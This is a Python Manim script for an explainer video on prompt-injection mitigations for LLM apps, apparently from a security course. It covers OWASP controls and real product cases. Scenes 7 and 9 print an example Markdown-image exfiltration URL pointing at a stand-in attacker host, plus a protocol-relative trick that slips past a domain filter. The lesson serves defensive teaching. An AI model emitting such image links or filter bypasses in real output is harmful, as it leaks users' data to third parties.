"""3Blue1Brown-style twin of "Controls that hold, and the image that leaks data" (w10d3-image), Manim CE with LaTeX.
Each scene waits for its narration lines by their start times in the timeline, and is padded to its exact length.
Facts: the seven OWASP mitigations; code-enforced ones hold (format checks, least privilege, human approval). Cases: Copilot
Studio and Agentforce (web forms), Superhuman (an email, Google Forms on the allow list), Forcepoint ($5,000 payment text).
render: TIMELINE=.../w10d3-image.timeline.json manim -r 2560,1440 --fps 30 w10d3-image.manim.py ImageLeak"""
import json, os
from manim import *

TL = json.load(open(os.environ["TIMELINE"]))
SC = {s["id"]: s for s in TL["scenes"]}
BG, INK, DIM = "#0f1013", "#ece6da", "#6b6f7a"
BLUE, GREEN, RED, GOLD, VIOLET = "#58c4dd", "#83c167", "#fc6255", "#f0c674", "#b294f0"
config.background_color = BG

TEX_ESC = {"\\": r"\textbackslash{}", "&": r"\&", "%": r"\%", "$": r"\$", "#": r"\#", "_": r"\_",
           "{": r"\{", "}": r"\}", "~": r"\textasciitilde{}", "^": r"\textasciicircum{}"}
TEX_SUB = [("<b>", r"\textbf{"), ("</b>", "}"), ("<i>", r"\emph{"), ("</i>", "}"), ("<tt>", r"\texttt{"), ("</tt>", "}"),
           ("“", "``"), ("”", "''"), ("’", "'"), ("→", r"$\rightarrow$"), ("×", r"$\times$"), ("·", r"$\cdot$"),
           ("≈", r"$\approx$"), ("…", r"\dots{}"), ("    ", r"\quad ")]


def tex(s):
    s = "".join(TEX_ESC.get(c, c) for c in s)
    for a, b in TEX_SUB:
        s = s.replace(a, b)
    return s


def T(s, size=36, color=INK):
    return Tex(tex(s), font_size=size, color=color)


def node(label, color, w=2.3, h=0.9, size=28):
    box = RoundedRectangle(corner_radius=0.18, width=w, height=h, stroke_color=color, stroke_width=3, fill_color=color, fill_opacity=0.12)
    return VGroup(box, T(label, size)).arrange(ORIGIN)


def link(a, b, color=DIM, buff=0.1, dashed=False):
    """An arrow between the nearest sides of two mobjects."""
    dx, dy = b.get_x() - a.get_x(), b.get_y() - a.get_y()
    if abs(dx) > abs(dy) * 1.2:
        A, B = (a.get_right(), b.get_left()) if dx > 0 else (a.get_left(), b.get_right())
    else:
        A, B = (a.get_bottom(), b.get_top()) if dy < 0 else (a.get_top(), b.get_bottom())
    ar = Arrow(A, B, buff=buff, stroke_width=3, color=color, max_tip_length_to_length_ratio=0.25, max_stroke_width_to_length_ratio=8)
    return DashedVMobject(ar, num_dashes=12) if dashed else ar


def rows(items, size=30, buff=0.28):
    """A left-aligned list of (text, colour) rows."""
    return VGroup(*[T(t, size, c) for t, c in items]).arrange(DOWN, buff=buff, aligned_edge=LEFT)


def bars(vals, labels, colors, unit=1.0, w=0.9, buff=0.7, size=26, tops=None):
    """Bars on a common floor, a label under each and an optional value on top."""
    g = VGroup(*[Rectangle(width=w, height=max(0.02, v * unit), stroke_width=0, fill_color=c, fill_opacity=0.85) for v, c in zip(vals, colors)])
    g.arrange(RIGHT, buff=buff, aligned_edge=DOWN)
    ls = VGroup(*[T(l, size, DIM).next_to(b, DOWN, buff=0.18) for b, l in zip(g, labels)])
    ts = VGroup(*[T(t, size, c).next_to(b, UP, buff=0.12) for b, t, c in zip(g, tops, colors)]) if tops else VGroup()
    return g, ls, ts


class ImageLeak(Scene):
    def until(self, t):
        dt = t - self.renderer.time
        if dt > 1e-3:
            self.wait(dt)

    def line(self, sid, k):
        return SC[sid]["lines"][k]["start"]

    def go(self, sid, k, *anims, rt=0.8):
        self.until(self.line(sid, k))
        if anims:
            self.play(*anims, run_time=rt)

    def mid(self, sid, k, frac, *anims, rt=0.5):  # an animation part way through line k
        ln = SC[sid]["lines"][k]
        self.until(ln["start"] + frac * (ln["end"] - ln["start"]))
        self.play(*anims, run_time=rt)

    def fin(self, sid, k, *anims, rt=0.6):  # the last line: drawn by the scene end minus 1.6 s
        self.until(min(self.line(sid, k), SC[sid]["end"] - 1.75 - rt))
        self.play(*anims, run_time=rt)

    def close(self, sid):
        self.until(SC[sid]["end"] - 0.55)
        if self.mobjects:
            self.play(*[FadeOut(m) for m in self.mobjects], run_time=0.45)
        self.until(SC[sid]["end"])

    def title(self, n, text):
        self.add(T(f"<b>{n}</b>    {text}", 28, DIM).to_corner(UL, buff=0.45))

    def construct(self):
        # 1 · Which controls hold?
        s = "ask"; self.title(1, "Which controls hold?")
        st = VGroup(*[Rectangle(width=4.0, height=0.45, stroke_color=c, stroke_width=3, fill_color=c, fill_opacity=0.15) for c in [BLUE, BLUE, VIOLET, GREEN, GREEN]]).arrange(UP, buff=0.12).shift(DOWN * 0.3)
        h = T("No single control stops injection, so you stack several.", 32, INK).shift(UP * 2.4)
        self.go(s, 0, FadeIn(h), rt=0.5)
        self.play(LaggedStart(*[FadeIn(x, shift=DOWN * 0.2) for x in st], lag_ratio=0.3), run_time=1.2)
        q = T("Which still hold when the model is fooled?", 32, VIOLET).shift(DOWN * 2.6)
        self.go(s, 1, Write(q), rt=0.8)
        self.close(s)

        # 2 · Seven mitigations
        s = "seven"; self.title(2, "Seven mitigations")
        h = T("OWASP, for model apps", 30, DIM).shift(UP * 2.7)
        items = ["constrain the model in the system prompt", "check output formats with plain code", "filter inputs and outputs",
                 "least privilege: only the access it needs", "human approval for risky actions", "separate and label untrusted content", "test with adversarial attacks"]
        rs = VGroup(*[VGroup(T(f"<b>{i + 1}</b>", 28, GOLD), T(t, 28)).arrange(RIGHT, buff=0.35) for i, t in enumerate(items)]).arrange(DOWN, buff=0.2, aligned_edge=LEFT).shift(DOWN * 0.3)
        self.go(s, 0, FadeIn(h), FadeIn(rs[0]), rt=0.5)
        self.mid(s, 0, 0.45, FadeIn(rs[1]), rt=0.4)
        self.mid(s, 0, 0.75, FadeIn(rs[2]), rt=0.4)
        self.go(s, 1, FadeIn(rs[3]), rt=0.4)
        self.mid(s, 1, 0.35, FadeIn(rs[4]), rt=0.4)
        self.mid(s, 1, 0.6, FadeIn(rs[5]), rt=0.4)
        self.mid(s, 1, 0.85, FadeIn(rs[6]), rt=0.4)
        self.close(s)

        # 3 · Code holds when the model is fooled
        s = "predict"; self.title(3, "Code holds when the model is fooled")
        g = T("Which ones still hold? Make a guess.", 34, VIOLET).shift(UP * 2.4)
        self.go(s, 0, Write(g), rt=0.7)
        hold = VGroup(T("hold: plain code", 30, GREEN), node("format checks", GREEN, w=3.6, h=0.7, size=24), node("least privilege", GREEN, w=3.6, h=0.7, size=24), node("human approval", GREEN, w=3.6, h=0.7, size=24)).arrange(DOWN, buff=0.25).shift(LEFT * 3.2 + DOWN * 0.5)
        hard = VGroup(T("make attacks harder", 30, GOLD), node("the system prompt", GOLD, w=3.6, h=0.7, size=24), node("filters", GOLD, w=3.6, h=0.7, size=24), node("labels", GOLD, w=3.6, h=0.7, size=24)).arrange(DOWN, buff=0.25).shift(RIGHT * 3.2 + DOWN * 0.5)
        self.go(s, 1, FadeIn(hold), rt=0.7)
        self.mid(s, 1, 0.4, FadeIn(hard), rt=0.7)
        cl = T("a clever attack still gets through", 26, RED).next_to(hard, DOWN, buff=0.25)
        self.mid(s, 1, 0.75, FadeIn(cl), rt=0.5)
        self.close(s)

        # 4 · A course, or a limit?
        s = "bank"; self.title(4, "A course, or a limit?")
        c = node("training course", GOLD, w=3.6).shift(LEFT * 3.2 + UP * 1.4)
        cn = T("makes a scam call harder", 26, DIM).next_to(c, DOWN, buff=0.25)
        l = VGroup(node("a limit on transfers", GREEN, w=3.8), node("a second sign-off", GREEN, w=3.8)).arrange(DOWN, buff=0.2).shift(RIGHT * 3.2 + UP * 1.0)
        ln = T("holds when the employee believes the caller", 26, GREEN).next_to(l, DOWN, buff=0.25)
        self.go(s, 0, FadeIn(c), FadeIn(cn), rt=0.5)
        self.mid(s, 0, 0.5, FadeIn(l), FadeIn(ln), rt=0.6)
        mp = rows([("the course = the system prompt", VIOLET), ("the limit and the sign-off = rules in code", VIOLET)], 30).shift(DOWN * 2.0)
        self.go(s, 1, FadeIn(mp[0]), rt=0.4)
        self.mid(s, 1, 0.5, FadeIn(mp[1]), rt=0.4)
        self.close(s)

        # 5 · The tool gate
        s = "gate"; self.title(5, "The tool gate")
        rt_ = VGroup(node("FAQ route", BLUE, w=2.6), node("payments route", BLUE, w=3.0)).arrange(DOWN, buff=0.9).shift(LEFT * 4.2 + UP * 0.9)
        tl = node("schedule payment", GOLD, w=3.4).shift(RIGHT * 0.4 + UP * 0.9)
        a1 = Arrow(rt_[0].get_right(), tl.get_left(), buff=0.1, color=RED, stroke_width=3)
        a2 = Arrow(rt_[1].get_right(), tl.get_left(), buff=0.1, color=GREEN, stroke_width=3)
        x = Cross(a1, stroke_color=RED, stroke_width=5).scale(0.35)
        self.go(s, 0, FadeIn(rt_), FadeIn(tl), GrowArrow(a2), GrowArrow(a1), rt=0.8)
        self.mid(s, 0, 0.6, Create(x), rt=0.4)
        ck = rows([("payee of the user, under a limit", INK), ("a person approves every payment, in code", GREEN), ("links and images: your own help domain only", INK)], 28).shift(RIGHT * 2.6 + DOWN * 1.6)
        self.go(s, 1, FadeIn(ck[0]), rt=0.4)
        self.mid(s, 1, 0.35, FadeIn(ck[1]), rt=0.4)
        self.mid(s, 1, 0.65, FadeIn(ck[2]), rt=0.4)
        self.close(s)

        # 6 · Real products
        s = "cases"; self.title(6, "Real products")
        cs = [("Copilot Studio, Agentforce", "hidden text in public web forms", "label every form field and email as untrusted"),
              ("Superhuman", "one hidden line in one email", "allow only your own domains for links and images"),
              ("Forcepoint", "attack text: force a $5,000 payment", "a human approval on every payment, in code")]
        rw = VGroup(*[VGroup(T(a, 34, GOLD), T(b, 30, INK), T(c, 30, GREEN)).arrange(DOWN, buff=0.14, aligned_edge=LEFT) for a, b, c in cs]).arrange(DOWN, buff=0.5, aligned_edge=LEFT).shift(DOWN * 0.2)
        for k in range(3):
            self.go(s, k, FadeIn(rw[k][:2], shift=RIGHT * 0.2), rt=0.5)
            self.mid(s, k, 0.65, FadeIn(rw[k][2]), rt=0.4)
        self.close(s)

        # 7 · The image trick
        s = "image"; self.title(7, "The image trick")
        md = node("1  the model writes a Markdown image", VIOLET, w=6.0, h=0.7, size=24).shift(UP * 1.8)
        url = T("<tt>![](https://attacker.example/x?d=4242)</tt>", 24, RED).next_to(md, DOWN, buff=0.3)
        self.go(s, 0, FadeIn(md), rt=0.5)
        self.mid(s, 0, 0.5, FadeIn(url), rt=0.5)
        ap = node("2  the chat app loads it", BLUE, w=4.2, h=0.7, size=24).shift(LEFT * 3.0 + DOWN * 1.0)
        sv = node("3  the attacker logs it", RED, w=4.2, h=0.7, size=24).shift(RIGHT * 3.0 + DOWN * 1.0)
        self.go(s, 1, FadeIn(ap), rt=0.5)
        self.mid(s, 1, 0.3, GrowArrow(link(ap, sv)), FadeIn(sv), rt=0.6)
        nb = T("Nobody clicks anything.", 32, GOLD).to_edge(DOWN, buff=0.6)
        self.mid(s, 1, 0.7, Write(nb), rt=0.6)
        self.close(s)

        # 8 · One outside domain?
        s = "allow"; self.title(8, "One outside domain?")
        q = T("Images from one outside domain only. Safe? Make a guess.", 32, VIOLET).shift(UP * 2.3)
        self.go(s, 0, Write(q), rt=0.8)
        al = node("allow list: forms.google.com", GOLD, w=5.4).shift(UP * 0.6)
        any_ = T("anyone can make a form there, and collect what arrives", 28, RED).next_to(al, DOWN, buff=0.35)
        self.go(s, 1, FadeIn(al), rt=0.5)
        self.mid(s, 1, 0.35, FadeIn(any_), rt=0.5)
        ok = T("Allow only domains that you control.", 34, GREEN).shift(DOWN * 1.8)
        self.mid(s, 1, 0.75, Write(ok), rt=0.7)
        self.close(s)

        # 9 · Two slashes
        s = "slashes"; self.title(9, "Two slashes")
        f = node("output filter: only your help domain", GREEN, w=6.0).shift(UP * 1.6)
        self.go(s, 0, FadeIn(f), rt=0.5)
        a = T("<tt>//attacker.example/x</tt>", 32, RED).shift(LEFT * 2.6 + DOWN * 0.2)
        b = T("<tt>https://attacker.example/x</tt>", 32, RED).shift(RIGHT * 2.9 + DOWN * 0.2)
        ar = Arrow(a.get_right(), b.get_left(), buff=0.2, color=DIM, stroke_width=3)
        br = T("the browser adds the scheme", 24, DIM).next_to(ar, DOWN, buff=0.2)
        self.mid(s, 0, 0.5, FadeIn(a), rt=0.5)
        self.go(s, 1, GrowArrow(ar), FadeIn(b), FadeIn(br), rt=0.7)
        csa = T("a real leak used this form (Cloud Security Alliance)", 26, GOLD).shift(DOWN * 2.2)
        self.mid(s, 1, 0.55, FadeIn(csa), rt=0.5)
        self.close(s)

        # 10 · Trust the layers in code
        s = "moral"; self.title(10, "Trust the layers in code")
        m = T("Stack the layers. Trust the ones in code.", 38, INK).shift(UP * 2.0)
        self.go(s, 0, Write(m), rt=0.8)
        r = VGroup(node("least privilege", GREEN, w=3.2), node("limits", GREEN, w=2.2), node("human approval", GREEN, w=3.2)).arrange(RIGHT, buff=0.4).shift(UP * 0.4)
        self.play(LaggedStart(*[FadeIn(x) for x in r], lag_ratio=0.4), run_time=1.0)
        d = T("links and images: your own domains only", 30, GOLD).shift(DOWN * 1.0)
        self.mid(s, 0, 0.6, FadeIn(d), rt=0.5)
        n = T("Next: jailbreaks, prompt leaks and red teaming", 28, VIOLET).to_edge(DOWN, buff=0.6)
        self.fin(s, 1, FadeIn(n), rt=0.5)
        self.close(s)
